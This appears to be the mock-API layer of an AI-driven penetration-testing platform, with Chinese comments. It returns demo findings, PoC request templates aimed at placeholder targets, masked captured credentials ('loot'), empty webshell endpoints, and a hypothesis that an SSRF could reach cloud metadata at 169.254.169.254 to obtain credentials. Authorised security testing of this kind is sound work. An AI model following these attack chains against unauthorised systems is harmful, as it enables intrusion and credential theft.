    if (!finding.task_id || !mockTasks.some((candidate) => candidate.id === finding.task_id)) {
      throw new Error("finding origin task or node is no longer available");
    }
    return {
      task_id: finding.task_id,
      intent_id: `mock-deepen-${Date.now()}`,
      state: "open",
      queued: false,
    };
  }
  // 修复建议（RAG）:GET /exploration/findings/<id>/advice —— 用漏洞标题/类别去知识库检索。
  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "advice" && m === "GET") {
    const f = mockFindings.find((x) => x.id === seg[2]);
    const query = f ? `${f.name ?? ""} ${f.vulnclass ?? ""}`.trim() : "";
    const needle = query.toLowerCase();
    const topK = Number(q.get("top_k")) || 4;
    const scored = MOCK_KNOWLEDGE_DOCS.map((doc) => {
      const hay = `${doc.title} ${doc.category} ${doc.content}`.toLowerCase();
      let score = 0;
      for (const tok of needle.split(/\s+/).filter(Boolean)) if (hay.includes(tok)) score += 1;
      return { doc, score };
    })
      .sort((a, z) => z.score - a.score)
      .slice(0, topK)
      .map((row, index) => ({
        doc_id: row.doc.id,
        title: row.doc.title,
        category: row.doc.category,
        scope: row.doc.scope,
        content: row.doc.content ?? "",
        score: Math.max(0.41, 0.88 - index * 0.12),
      }));
    return { mode: "semantic", query, hits: scored };
  }

  // 误报学习:GET /exploration/findings/<id>/fp-suggestion —— demo 对 xss 类别给命中示例。
  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "fp-suggestion" && m === "GET") {
    const f = mockFindings.find((x) => x.id === seg[2]);
    const cls = (f?.vulnclass ?? "").toLowerCase();
    if (cls.includes("xss") || cls.includes("反射")) {
      return {
        match: true,
        signature: `${cls}|*`,
        hits: 3,
        confidence: "high",
        sample_name: "搜索框反射型 XSS",
        reason: "经复核为前端已做输出编码，无法注入",
        note: "历史上相同类别且相同名称的漏洞被判为误报",
      };
    }
    return { match: false };
  }
  // 误报学习签名列表:GET/DELETE /findings/fp-signatures
  if (seg[0] === "findings" && seg[1] === "fp-signatures") {
    if (m === "DELETE") return { ok: true };
    return {
      items: [
        {
          signature: "xss|搜索框反射型 xss",
          vulnclass: "xss",
          name_norm: "搜索框反射型 xss",
          sample_name: "搜索框反射型 XSS",
          hits: 3,
          reason: "经复核为前端已做输出编码，无法注入",
          first_at: new Date(Date.now() - 864e5 * 6).toISOString(),
          last_at: new Date(Date.now() - 864e5).toISOString(),
        },
      ],
    };
  }

  // PoC/复现脚本生成器:GET /exploration/findings/<id>/poc?format=&mode= —— demo 确定性渲染。
  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "poc" && m === "GET") {
    const f = mockFindings.find((x) => x.id === seg[2]);
    const format = ["python", "http"].includes(q.get("format") || "") ? (q.get("format") as string) : "curl";
    const mode = q.get("mode") === "destructive" ? "destructive" : "verify";
    const bindings = mockTrafficBindings(seg[2]);
    const snap = bindings.find((x) => x.role === "proof")?.snapshot ?? bindings[0]?.snapshot;
    const derived = !snap;
    const url = snap?.url ?? "https://TARGET/PATH";
    const method = (snap?.method ?? "GET").toUpperCase();
    const label = f?.name || f?.vulnclass || "(未命名)";
    const banner =
      mode === "destructive"
        ? "⚠ 破坏性模式: 此脚本可能对目标造成实际更改, 仅在明确授权范围内运行."
        : "验证模式: 按抓包原样复现, 仅用于确认漏洞是否存在.";
    const head = [`# ${(f?.vulnclass || "FINDING").toUpperCase()} PoC — ${label}`];
    if (f?.severity) head.push(`# 严重度: ${f.severity}`);
    head.push(`# ${banner}`);
    if (derived) head.push("# 注意: 本漏洞无抓包证据, 下方请求为推断骨架, 需人工补全参数/payload.");
    head.push("#");
    let source = "";
    if (format === "python") {
      source = `${head.join("\n")}\nimport requests\n\nurl = ${JSON.stringify(url)}\nheaders = {}\n\nr = requests.request(${JSON.stringify(method)}, url, headers=headers, timeout=15, verify=False)\nprint(r.status_code)\nprint(r.text[:2000])\n`;
    } else if (format === "http") {
      let host = "TARGET";
      let pathq = "/";
      try {
        const u = new URL(url);
        host = u.host;
        pathq = u.pathname + u.search || "/";
      } catch {}
      source = `${head.join("\n")}\n${method} ${pathq} HTTP/1.1\nHost: ${host}\n\n`;
    } else {
      source = `${head.join("\n")}\ncurl -i -sk \\\n  -X ${method} '${url}'\n`;
    }
    const language = format === "curl" ? "bash" : format;
    return { format, mode, language, derived, source };
  }

  // 关联流量证据:列表 / 绑定 / 编辑 / 解绑 / 排序 / 单条报文详情(demo 内存态)。
  // seg = ["exploration","findings",<id>,"traffic", ...]
  if (seg[0] === "exploration" && seg[1] === "findings" && seg[3] === "traffic") {
    const findingID = seg[2];
    if (!mockFindings.some((item) => item.id === findingID)) throw new Error("漏洞不存在");
    const bindings = mockTrafficBindings(findingID);
    const bumpVersion = () => {
      mockFindingTrafficVersion[findingID] = (mockFindingTrafficVersion[findingID] ?? 1) + 1;
    };

    // 单条报文详情:GET /traffic/{binding_id}
    if (seg.length === 5 && seg[4] !== "order" && m === "GET") {
      const binding = bindings.find((item) => item.id === seg[4]);
      if (!binding) throw new Error("证据不存在");
      const body = mockEvidenceBodies[binding.snapshot.source_traffic_id] ?? { req: "", resp: "" };
      return {
        binding: structuredClone(binding),
        request: mockEvidencePreview(body.req),
        response: mockEvidencePreview(body.resp),
      };
    }
    // 报文正文分页:GET /traffic/{binding_id}/body —— demo 正文不截断,直接返回空续页。
    if (seg.length === 6 && seg[5] === "body" && m === "GET") {
      const binding = bindings.find((item) => item.id === seg[4]);
      if (!binding) throw new Error("证据不存在");
      const body = mockEvidenceBodies[binding.snapshot.source_traffic_id] ?? { req: "", resp: "" };
      const side = q.get("side") === "request" ? body.req : body.resp;
      return mockEvidencePreview(side);
    }
    // 绑定流量:POST /traffic
    if (seg.length === 4 && m === "POST") {
      const refs = Array.isArray(b.traffic_refs) ? (b.traffic_refs as MockBindingSeed[]) : [];
      for (const ref of refs) {
        if (!ref.traffic_id || bindings.some((item) => item.snapshot.source_traffic_id === ref.traffic_id)) continue;
        bindings.push({
          id: String(++mockBindingSeq),
          finding_id: findingID,
          snapshot_id: `snap-${ref.traffic_id}`,
          role: ref.role ?? "supporting",
          note: ref.note ?? "",
          position: bindings.length,
          created_at: new Date().toISOString(),
          snapshot: mockBuildSnapshot(ref.traffic_id),
        });
      }
      bumpVersion();
      return mockTrafficSummary(findingID);
    }
    // 排序:PUT /traffic/order
    if (seg.length === 5 && seg[4] === "order" && m === "PUT") {
      const order = Array.isArray(b.binding_ids) ? (b.binding_ids as string[]) : [];
      bindings.sort((left, right) => order.indexOf(left.id) - order.indexOf(right.id));
      bumpVersion();
      return mockTrafficSummary(findingID);
    }
    // 编辑说明 / 解绑:PATCH|DELETE /traffic/{binding_id}
    if (seg.length === 5 && (m === "PATCH" || m === "DELETE")) {
      const index = bindings.findIndex((item) => item.id === seg[4]);
      if (index < 0) throw new Error("证据不存在");
      if (m === "DELETE") {
        bindings.splice(index, 1);
      } else {
        if (typeof b.role === "string") bindings[index].role = b.role as TrafficEvidenceRole;
        if (typeof b.note === "string") bindings[index].note = b.note;
      }
      bumpVersion();
      return mockTrafficSummary(findingID);
    }
    // 列表:GET /traffic
    return mockTrafficSummary(findingID);
  }
  // 单条 finding:GET 详情 / PATCH 改状态/严重度/名称/类别(demo 直接改内存对象)。
  if (seg[0] === "exploration" && seg[1] === "findings" && seg.length === 3 && seg[2] !== "stats") {
    const f = mockFindings.find((x) => x.id === seg[2]);
    if (!f) return {};
    if (m === "PATCH") {
      if (typeof b.status === "string") f.status = b.status as typeof f.status;
      if (typeof b.severity === "string") f.severity = b.severity as typeof f.severity;
      if (typeof b.name === "string") f.name = b.name;
      if (typeof b.vulnclass === "string") f.vulnclass = b.vulnclass;
    }
    const contextTaskId = q.get("context_task");
    const contextTask = contextTaskId ? mockTasks.find((item) => item.id === contextTaskId) : undefined;
    const inherited = !!(
      contextTask &&
      f.task_id &&
      f.task_id !== contextTask.id &&
      contextTask.source_task_ids?.includes(f.task_id)
    );
    return {
      ...f,
      finding_id: f.id,
      traffic_count: mockTrafficCount(f.id),
      ...(inherited ? { inherited: true, source_task_id: f.task_id } : {}),
    };
  }
  if (path === "/exploration/findings") {
    // finding_id=id：真后端用独立表行 id 作为状态/详情句柄,mock 里用自身 id 顶上。
    // report 仅详情接口返回,列表剥掉(与后端一致)。
    const withFid = (f: (typeof mockFindings)[number]) => ({
      ...f,
      report: undefined,
      finding_id: f.id,
      traffic_count: mockTrafficCount(f.id),
    });
    if (task) {
      const owner = mockTasks.find((item) => item.id === task);
      const sources = new Set(owner?.source_task_ids ?? []);
      return mockFindings
        .filter((f) => f.task_id === task || (!!f.task_id && sources.has(f.task_id)))
        .map((f) => ({
          ...withFid(f),
          ...(f.task_id !== task ? { inherited: true, source_task_id: f.task_id } : {}),
        }));
    }
    // 全局:带 page/limit → 分页对象;否则裸数组(dashboard)。
    if (!q.has("page") && !q.has("limit")) return mockFindings.map(withFid);
    const sev = { critical: 4, high: 3, medium: 2, low: 1 } as const;
    const list = mockApplyAssetScope(mockFilterFindings(q), q.get("asset_scope"));
    list.sort((a, b) =>
      q.get("sort") === "severity"
        ? sev[b.severity] - sev[a.severity] || +new Date(b.ts) - +new Date(a.ts)
        : +new Date(b.ts) - +new Date(a.ts),
    );
    const rawPage = Number(q.get("page") ?? 1);
    const rawPageSize = Number(q.get("limit") ?? 20);
    const page = Number.isFinite(rawPage) && rawPage > 0 ? Math.floor(rawPage) : 1;
    const pageSize = Number.isFinite(rawPageSize) && rawPageSize > 0 ? Math.min(200, Math.floor(rawPageSize)) : 20;
    return {
      items: list.slice((page - 1) * pageSize, page * pageSize).map(withFid),
      total: list.length,
      page,
      page_size: pageSize,
    };
  }
  if (path === "/exploration/intents") {
    if (q.has("page")) {
      const before = Number(q.get("before") ?? 0);
      const limit = Math.max(1, Number(q.get("limit") ?? 300));
      let list = mockIntents;
      if (before > 0) list = list.filter((intent) => Number(intent.id.replace(/\D/g, "") || intent.id) < before);
      return { items: list.slice(0, limit), has_more: list.length > limit };
    }
    return mockIntents;
  }
  if (path === "/exploration/tokens") {
    const selectedTask = task ? mockTasks.find((item) => item.id === task) : undefined;
    return {
      workers: D.tokenWorkers,
      sessions: D.tokenSessions,
      total: selectedTask?.tokens ?? D.tokenTotal,
    };
  }
  if (path === "/exploration/graph") return D.explorationGraph;
  // 播报板:和后端 /exploration/nodes 同语义 —— 按创建顺序(mock 里用 ts + id)分页,
  // 并带上这一页涉及的边与边另一端的节点。
  if (path === "/exploration/nodes") {
    const all = D.explorationGraph.nodes;
    const kinds = new Set((q.get("kind") ?? "").split(",").filter(Boolean));
    const states = new Set((q.get("state") ?? "").split(",").filter(Boolean));
    const needle = (q.get("q") ?? "").trim().toLowerCase();
    const asc = q.get("order") === "asc";
    const page = Math.max(1, Number(q.get("page") ?? 1));
    const size = Math.min(200, Math.max(1, Number(q.get("size") ?? 20)));
    const rank = (id: string) => all.findIndex((n) => n.id === id);
    const matched = all
      .filter((n) => (kinds.size === 0 || kinds.has(n.type)) && (states.size === 0 || states.has(n.state)))
      .filter(
        (n) =>
          !needle ||
          // 内容 / 来源 / 节点 id 任一命中即可(id 兼容「#41」写法)。
          `${n.payload ?? ""} ${n.origin} ${n.id}`.toLowerCase().includes(needle.replace(/^#/, "")),
      )
      .sort((a, b) => {
        const d = Date.parse(a.ts) - Date.parse(b.ts) || rank(a.id) - rank(b.id);
        return asc ? d : -d;
      });
    const items = matched.slice((page - 1) * size, page * size);
    const onPage = new Set(items.map((n) => n.id));
    const edges = D.explorationGraph.edges.filter((e) => onPage.has(e.src) || onPage.has(e.dst));
    const refs: Record<string, (typeof all)[number]> = {};
    for (const e of edges) {
      for (const id of [e.src, e.dst]) {
        if (onPage.has(id) || refs[id]) continue;
        const node = all.find((n) => n.id === id);
        if (node) refs[id] = node;
      }
    }
    // 顺带带上本页节点(含邻居)锚定的资产,供展开时展示。
    const assets: Record<string, ReturnType<typeof D.nodeAssetsFor>> = {};
    for (const id of new Set([...onPage, ...Object.keys(refs)])) {
      const anchored = D.nodeAssetsFor(id);
      if (anchored.length > 0) assets[id] = anchored;
    }
    return { items, total: matched.length, page, size, edges, refs, assets };
  }
  if (path === "/exploration/activity" && seg.length === 2) {
    const since = Number(q.get("since") ?? 0);
    const limit = Math.max(1, Number(q.get("limit") ?? 300));
    const items = mockActivity.filter((item) => item.seq > since).slice(0, limit);
    return { items, cursor: items.length ? items[items.length - 1].seq : since };
  }
  if (path === "/exploration/activity/history") {
    // 倒序分页历史:before=0 → 最新一页;before=<seq> → 更旧一页。
    // session: all=全部 lane 合并 | main=主 Agent | plan=规划 | intent:<id>=单意图。
    const before = Number(q.get("before") ?? 0);
    const limit = Math.max(1, Number(q.get("limit") ?? 200));
    const session = q.get("session") ?? "all";
    const bySession = (a: (typeof mockActivity)[number]) => {
      if (session === "all") return true;
      if (session === "main") return a.worker === "mainagent";
      if (session === "plan") return a.worker === "planner";
      if (session.startsWith("intent:")) return String(a.intent_id ?? "") === session.slice("intent:".length);
      return true;
    };
    const sorted = mockActivity.filter(bySession).sort((a, b) => a.seq - b.seq);
    const upto = before > 0 ? sorted.filter((a) => a.seq < before) : sorted;
    const page = upto.slice(-limit);
    return {
      items: page,
      snapshot_cursor: sorted.length ? sorted[sorted.length - 1].seq : 0,
      earliest_cursor: page.length ? page[0].seq : 0,
      has_more: upto.length > page.length,
    };
  }
  if (seg[0] === "exploration" && seg[1] === "activity" && seg.length === 3) {
    const a = mockActivity.find((x) => x.seq === Number(seg[2]));
    return { detail: a?.detail ?? a?.summary ?? "" };
  }
  if (path === "/tokens/daily") return D.dailyTokens;
  if (path === "/tokens/conversations") return D.convTokens;

  // ── traffic / audit / settings ──
  if (path === "/audit") return D.audit;
  if (path === "/traffic" && m === "DELETE") return { deleted: 0 };
  if (path === "/traffic/hosts" && m === "DELETE") return { deleted: (b.hosts as unknown[])?.length ?? 0 };
  if (path === "/traffic/hosts") return { hosts: D.trafficHosts };
  if (path === "/traffic") return D.traffic;
  if (path === "/traffic/exchange") return D.trafficDetail;
  if (path === "/settings" && m === "GET") return D.settings;
  if (path === "/settings" && m === "PUT") return { ...D.settings, ...b };
  if (path === "/settings/web-search/test") return { ok: true, count: 5, backend: D.settings.web_search_backend };
  if (path === "/settings/python/detect") return { python_interpreter: "/usr/bin/python3" };
  if (path === "/chat")
    return { reply: "（demo）我已把该建议注入为一条高优意图，work agent 会尽快执行。", mode: "hint" };
  if (path === "/gc") return { removed: 0 };

  // ── 工具执行历史 ──
  if (path === "/commands" && m === "GET") return { commands: D.commandRecords, total: D.commandRecords.length };
  if (path === "/commands/stats" && m === "GET") {
    const tally = new Map<string, { tool: string; total: number; errors: number }>();
    for (const c of D.commandRecords) {
      const tool = c.tool || "-";
      const s = tally.get(tool) ?? { tool, total: 0, errors: 0 };
      s.total++;
      if (c.is_error) s.errors++;
      tally.set(tool, s);
    }
    return { stats: [...tally.values()].sort((a, b) => b.total - a.total || a.tool.localeCompare(b.tool)) };
  }

  // ── LLM ──
  if (path === "/llm/records" && m === "GET") return { records: mockLLMRecords, total: mockLLMRecords.length };
  if (path === "/llm/records" && m === "DELETE") return { deleted: 0 };
  if (path === "/llm/records/tasks") {
    const counts = new Map<string, number>();
    for (const record of mockLLMRecords) {
      if (record.task_id) counts.set(record.task_id, (counts.get(record.task_id) ?? 0) + 1);
    }
    return { tasks: [...counts].map(([task_id, count]) => ({ task_id, count })) };
  }
  if (seg[0] === "llm" && seg[1] === "records" && seg.length === 3 && m === "GET") {
    return D.llmRecordDetail(Number(seg[2]), mockLLMRecords);
  }
  if (path === "/llm" && m === "GET") return D.llmConfig;
  if (path === "/llm" && m === "POST") return { ok: true };
  if (path === "/llm/test")
    return { ok: true, latency_ms: 128, model: String(b.model ?? "claude-opus-4-8"), reply: "OK" };
  if (path === "/llm/profiles" && m === "GET") return { profiles: D.llmProfiles };
  if (path === "/llm/profiles" && m === "POST") return { id: Number(b.id) || 3 };
  if (path === "/llm/profiles/active") return { ok: true };
  if (path === "/llm/pool" && m === "GET") return D.llmPool;
  if (path === "/llm/pool/reset")
    return { ...D.llmPool, chain: D.llmPool.chain.map((c) => ({ ...c, state: "ok", fails: 0, cooldown_secs: 0 })) };
  if (seg[0] === "llm" && seg[1] === "profiles" && seg.length === 3 && m === "DELETE")
    return { deleted: Number(seg[2]) };

  // ── agents ──
  if (path === "/agents" && m === "GET") return { agents: D.agents };
  if (path === "/agents" && m === "POST")
    return {
      id: "9",
      key: String(b.key ?? "custom"),
      name: String(b.name ?? ""),
      role: "custom",
      builtin: false,
      enabled: true,
    };
  if (seg[0] === "agents" && seg.length === 2 && m === "GET") return D.agentDetail(seg[1]);
  if (seg[0] === "agents" && seg[2] === "triggers" && m === "GET") return { triggers: [] };
  if (seg[0] === "agents" && seg[2] === "prompts") return { versions: D.agentDetail(seg[1]).versions };
  if (seg[0] === "agents" && seg[2] === "variables") return { variables: D.agentDetail(seg[1]).variables };
  if (seg[0] === "agents" && seg[2] === "prompt" && seg[3] === "preview")
    return { rendered: String(b.template ?? "").replace(/\{\{\.(\w+)\}\}/g, "«$1»") };
  if (seg[0] === "agents" && seg[2] === "visibility" && m === "GET") return D.agentDetail(seg[1]).visibility;

  // ── conversations ──
  if (path === "/conversations" && m === "GET") {
    sortMockConversations();
    return {
      conversations: structuredClone(
        mockConversations.map((conversation) => ({
          ...conversation,
          running: mockRetests.some(
            (item) => item.conversation_id === conversation.id && ["pending", "running"].includes(item.status),
          ),
        })),
      ),
    };
  }
  if (path === "/conversations" && m === "POST") {
    const now = new Date().toISOString();
    const title = String(b.title ?? "").trim() || "新对话";
    const conversation: Conversation = {
      id: mockConversations.reduce((max, item) => Math.max(max, item.id), 0) + 1,
      agent_key: String(b.agent_key ?? "mainagent"),
      title,
      llm_profile_id: typeof b.llm_profile_id === "number" ? b.llm_profile_id : undefined,
      pinned: false,
      created_at: now,
      updated_at: now,
    };
    mockConversations.unshift(conversation);
    return structuredClone(conversation);
  }
  if (seg[0] === "conversations" && seg.length === 2 && m === "PATCH") {
    const conversation = mockConversations.find((item) => item.id === Number(seg[1]));
    if (!conversation) return {};
    if (typeof b.title === "string") conversation.title = b.title.trim();
    if (typeof b.pinned === "boolean") {
      conversation.pinned = b.pinned;
      conversation.pinned_at = b.pinned ? (conversation.pinned_at ?? new Date().toISOString()) : null;
    }
    conversation.updated_at = new Date().toISOString();
    sortMockConversations();
    return structuredClone(conversation);
  }
  if (seg[0] === "conversations" && seg.length === 2 && m === "DELETE") {
    const id = Number(seg[1]);
    stopMockRetest(id);
    const index = mockConversations.findIndex((item) => item.id === id);
    if (index >= 0) mockConversations.splice(index, 1);
    for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
    return { deleted: id };
  }
  if (path === "/conversations/delete/batch" && m === "POST") {
    const ids = Array.isArray(b.ids)
      ? [...new Set(b.ids.map(Number).filter((id) => Number.isInteger(id) && id > 0))]
      : [];
    const items = ids.map((id) => {
      const index = mockConversations.findIndex((item) => item.id === id);
      if (index < 0) return { id, ok: false, error: "conversation not found" };
      mockConversations.splice(index, 1);
      stopMockRetest(id);
      for (const retest of mockRetests) if (retest.conversation_id === id) retest.conversation_id = null;
      return { id, ok: true };
    });
    return { items };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && seg.length === 3 && m === "GET") {
    const items = mockRetestMessages[Number(seg[1])] ?? D.conversationMessages[Number(seg[1])] ?? [];
    const running = mockRetests.some(
      (item) => item.conversation_id === Number(seg[1]) && ["pending", "running"].includes(item.status),
    );
    return { items, cursor: items.length ? items[items.length - 1].seq : 0, running };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && seg.length === 4) {
    const msgs = mockRetestMessages[Number(seg[1])] ?? D.conversationMessages[Number(seg[1])] ?? [];
    const a = msgs.find((x) => x.seq === Number(seg[3]));
    return { detail: a?.detail ?? a?.summary ?? "" };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && m === "POST") return { status: "ok" };
  if (seg[0] === "conversations" && seg[2] === "stop") {
    stopMockRetest(Number(seg[1]));
    return { status: "stopped" };
  }

  // ── tools ──
  if (path === "/tools" && m === "GET") return { tools: D.tools };
  if (path === "/tools/custom" && m === "POST") return { key: String(b.key ?? "custom-tool") };
  if (path === "/tools/custom/test") return { output: "（demo）工具执行输出示例。", is_error: false };

  // ── mcp ──
  if (path === "/mcp" && m === "GET") return { servers: D.mcpServers };
  if (path === "/mcp" && m === "POST") return { id: 3 };
  if (seg[0] === "mcp" && seg[2] === "tools") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
  if (seg[0] === "mcp" && seg[2] === "refresh") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
  if (seg[0] === "mcp" && seg.length === 2 && m === "DELETE") return { deleted: Number(seg[1]) };

  // ── scopesentry（demo：未配置）──
  if (path === "/sync/scopesentry/status")
    return { exists: false, configured: false, enabled: false, reachable: false, tools: [] };
  if (path === "/sync/scopesentry/projects") return { projects: [], tag: {} };
  if (path === "/sync/scopesentry/tasks") return { tasks: [] };
  if (path === "/sync/scopesentry/sync") return { synced: {}, companies: null, warnings: null, errors: null };

  // ── skills ──
  if (path === "/skills" && m === "GET") return { skills: D.skills };
  if (path === "/skills/missing") return { missing: D.missingSkills };
  if (seg[0] === "skills" && seg[2] === "usage") return { calls: D.skillCalls };
  if (path === "/skills" && m === "POST") return { name: String(b.name ?? "new-skill") };
  if (seg[0] === "skills" && seg[2] === "files" && seg.length === 3) return { files: ["SKILL.md"] };
  if (seg[0] === "skills" && seg[2] === "files" && seg.length >= 4)
    return { content: "# SKILL.md\n\n（demo）这是该 skill 的说明文件示例。", file: seg.slice(3).join("/") };

  // ── visibility ──
  if (seg[0] === "visibility" && m === "GET") return { agents: [] };

  // ── intercept ──
  if (path === "/intercept/rules" && m === "GET") return { rules: D.interceptRules };
  if (seg[0] === "intercept" && seg[1] === "rules" && seg[3] === "toggle")
    return { ok: true, enabled: b.enabled ?? true };
  if (path === "/intercept/pending" && m === "GET")
    return { pending: mockInterceptHistory.filter((r) => r.status === "pending") };
  if (seg[0] === "intercept" && seg[1] === "pending" && seg[3] === "decide") {
    const id = Number(seg[2]);
    const row = mockInterceptHistory.find((r) => r.id === id) ?? mockInterceptPending.find((r) => r.id === id);
    if (row?.status !== "pending") throw new Error("审批已处理或不存在，请刷新记录");
    if (b.decision !== "allowed" && b.decision !== "denied") throw new Error("无效审批动作");
    row.status = b.decision;
    row.decided_at = new Date().toISOString();
    const detail = mockInterceptDetails[id];
    if (detail) {
      detail.effective_action = b.decision === "allowed" ? "allow" : "deny";
      detail.decision_reason = b.decision === "allowed" ? "人工允许执行" : "人工拒绝执行";
      detail.execution_status = b.decision === "allowed" ? "unknown" : "not_executed";
      detail.output = b.decision === "allowed" ? "演示模式未执行工具。" : "";
    }
    return { ok: true };
  }
  if (seg[0] === "intercept" && seg[1] === "history" && seg.length === 3) {
    const row = mockInterceptHistory.find((r) => r.id === Number(seg[2]));
    if (!row) throw new Error("审批记录不存在");
    return { ...row, audit: mockInterceptDetails[row.id] ?? null };
  }
  if (seg[0] === "intercept" && seg[1] === "pending" && seg.length === 3 && m === "GET")
    return mockInterceptPending.find((p) => p.id === Number(seg[2])) ?? null;
  if (path === "/intercept/history" || (seg[0] === "intercept" && seg[1] === "task")) {
    const status = q.get("status") || "";
    const decisionSource = q.get("decision_source") || "";
    if (status && !["pending", "allowed", "denied", "timeout"].includes(status)) throw new Error("无效审批状态");
    if (decisionSource && !["model", "rule", "unknown"].includes(decisionSource)) throw new Error("无效判定来源");
    const filtered = mockInterceptHistory.filter((row) => {
      const source =
        row.decision_source || (row.rule_id ? "rule" : row.reason?.startsWith("[模型]") ? "model" : "unknown");
      return (
        (seg[1] !== "task" || row.task_id === decodeURIComponent(seg[2])) &&
        (!status || row.status === status) &&
        (!decisionSource || source === decisionSource)
      );
    });
    if (!q.has("page") && !q.has("size") && !status && !decisionSource)
      return { items: filtered, total: filtered.length };
    const page = Math.max(1, Number(q.get("page")) || 1);
    const size = Math.min(100, Math.max(1, Number(q.get("size")) || 20));
    const offset = (page - 1) * size;
    return {
      items: filtered.slice(offset, offset + size),
      total: filtered.length,
      page,
      page_size: size,
    };
  }
  if (path === "/intercept/tool-config") return { enabled_tools: ["bash"] };
  if (path === "/intercept/judge" && m === "GET")
    return {
      enabled: false,
      profile_id: 0,
      prompt: "",
      timeout_seconds: 15,
      fail_action: "allow",
      ask_timeout_seconds: 300,
      ask_timeout_action: "deny",
    };
  if (path === "/intercept/judge" && m === "PUT") return { ok: true };
  if (path === "/intercept/judge/usage" && m === "GET")
    return {
      calls: 0,
      input_tokens: 0,
      output_tokens: 0,
      cache_read_tokens: 0,
      cache_write_tokens: 0,
      daily: [],
    };

  // ── 旁路提问(/btw)：demo 无旁路会话 ──
  // 必须显式命中：路径以 s 结尾会被下面的读兜底判成集合返回 []，items 就成了 undefined。
  if (seg.at(-1) === "side-questions") {
    if (m === "GET") return { items: [], current: null, next_cursor: 0, snapshot: null };
    if (m === "POST") throw new Error("演示模式不支持旁路提问");
  }

  // ── WebShell：响应是对象而非集合，必须显式命中，否则读兜底会返回 []，
  // 页面读到的 r.entries 就成了 Array.prototype.entries。
  if (path === "/webshell/sessions" && m === "GET") return { sessions: [], store: "" };
  if (path === "/webshell/payloads" && m === "GET") return { entries: [], dir: "" };

  // ── 知识库：/knowledge 不以 s 结尾，读兜底会给 {}，页面 docs.map 直接崩。──
  if (path === "/knowledge" && m === "GET") {
    const scope = q.get("scope") ?? "";
    return MOCK_KNOWLEDGE_DOCS.filter((doc) => !scope || doc.scope === scope);
  }
  if (path === "/knowledge/categories" && m === "GET") {
    return [...new Set(MOCK_KNOWLEDGE_DOCS.map((doc) => doc.category))];
  }
  if (path === "/knowledge/config" && m === "GET") {
    return {
      enabled: true,
      base_url: "https://api.example.com/v1",
      model: "bge-m3",
      dim: 1024,
      has_key: true,
      vector_available: true,
      semantic_ready: true,
      docs_global: MOCK_KNOWLEDGE_DOCS.filter((doc) => doc.scope === "global").length,
      docs_task: MOCK_KNOWLEDGE_DOCS.filter((doc) => doc.scope === "task").length,
    };
  }
  if (path === "/knowledge/search" && m === "POST") {
    const needle = String(b.query ?? "")
      .trim()
      .toLowerCase();
    const hits = MOCK_KNOWLEDGE_DOCS.filter(
      (doc) => !needle || `${doc.title} ${doc.category} ${doc.content}`.toLowerCase().includes(needle),
    )
      .slice(0, Number(b.top_k) || 5)
      .map((doc, index) => ({
        doc_id: doc.id,
        title: doc.title,
        category: doc.category,
        scope: doc.scope,
        content: doc.content ?? "",
        score: Math.max(0.42, 0.91 - index * 0.11),
      }));
    return { mode: "semantic", hits };
  }
  if (seg[0] === "knowledge" && seg.length === 2 && /^\d+$/.test(seg[1]) && m === "GET") {
    return MOCK_KNOWLEDGE_DOCS.find((doc) => doc.id === Number(seg[1])) ?? {};
  }

  // ── 攻击路线图扩建 mock（A1-E2）──
  if (seg[0] === "tasks" && seg[2] === "attack-graph" && m === "GET") {
    return {
      nodes: [
        {
          id: "10",
          kind: "goal",
          state: "done",
          title: "目标：app.acme.test",
          in_degree: 0,
          confluence: false,
          is_finding: false,
          ts: "2026-11-15T10:00:00Z",
        },
        {
          id: "21",
          kind: "fact",
          state: "done",
          title: "发现登录接口 /api/login",
          in_degree: 1,
          confluence: false,
          is_finding: false,
          ts: "2026-11-15T10:05:00Z",
        },
        {
          id: "22",
          kind: "fact",
          state: "done",
          title: "参数 redirect 可控",
          in_degree: 1,
          confluence: false,
          is_finding: false,
          ts: "2026-11-15T10:06:00Z",
        },
        {
          id: "30",
          kind: "finding",
          state: "confirmed",
          title: "SSRF via redirect",
          severity: "high",
          in_degree: 2,
          confluence: true,
          is_finding: true,
          ts: "2026-11-15T10:12:00Z",
        },
      ],
      edges: [
        { from: "10", to: "21", rel: "spawns" },
        { from: "10", to: "22", rel: "spawns" },
        { from: "21", to: "30", rel: "yields" },
        { from: "22", to: "30", rel: "yields" },
      ],
      confluences: 1,
      node_count: 4,
      edge_count: 4,
    };
  }
  if (seg[0] === "tasks" && seg[2] === "loot" && m === "GET") {
    return {
      items: [
        {
          id: 1,
          task_id: seg[1],
          kind: "credential",
          label: "admin@app / 管理员会话",
          value_preview: "eyJh…****(182)",
          scope_asset: "app.acme.test",
          source_finding: "弱口令",
          note: "",
          created_at: "2026-11-15T10:20:00Z",
        },
        {
          id: 2,
          task_id: seg[1],
          kind: "token",
          label: "内部 API Bearer",
          value_preview: "sk-l…****(48)",
          scope_asset: "api.acme.test",
          note: "",
          created_at: "2026-11-15T10:25:00Z",
        },
      ],
    };
  }
  if (seg[0] === "tasks" && seg[2] === "board" && m === "GET") {
    return {
      entries: [
        {
          id: 1,
          task_id: seg[1],
          lane: "web-recon",
          key: "subdomains",
          value: "发现 7 个子域",
          created_at: "2026-11-15T10:10:00Z",
        },
        {
          id: 2,
          task_id: seg[1],
          lane: "auth-break",
          key: "login",
          value: "/api/login 存在限速绕过",
          created_at: "2026-11-15T10:14:00Z",
        },
      ],
      claims: [
        {
          id: 1,
          task_id: seg[1],
          asset_key: "app.acme.test",
          claimed_by: "web-recon",
          status: "claimed",
          note: "",
          created_at: "2026-11-15T10:09:00Z",
          updated_at: "2026-11-15T10:09:00Z",
        },
        {
          id: 2,
          task_id: seg[1],
          asset_key: "api.acme.test",
          claimed_by: "auth-break",
          status: "done",
          note: "",
          created_at: "2026-11-15T10:11:00Z",
          updated_at: "2026-11-15T10:30:00Z",
        },
      ],
    };
  }
  if (seg[0] === "tasks" && seg[2] === "hypotheses" && m === "GET") {
    return {
      items: [
        {
          id: 1,
          task_id: seg[1],
          statement: "该 SSRF 可访问云元数据服务换取临时云凭据",
          rationale: "SSRF 落点若能到 169.254.169.254（源自漏洞：SSRF via redirect）",
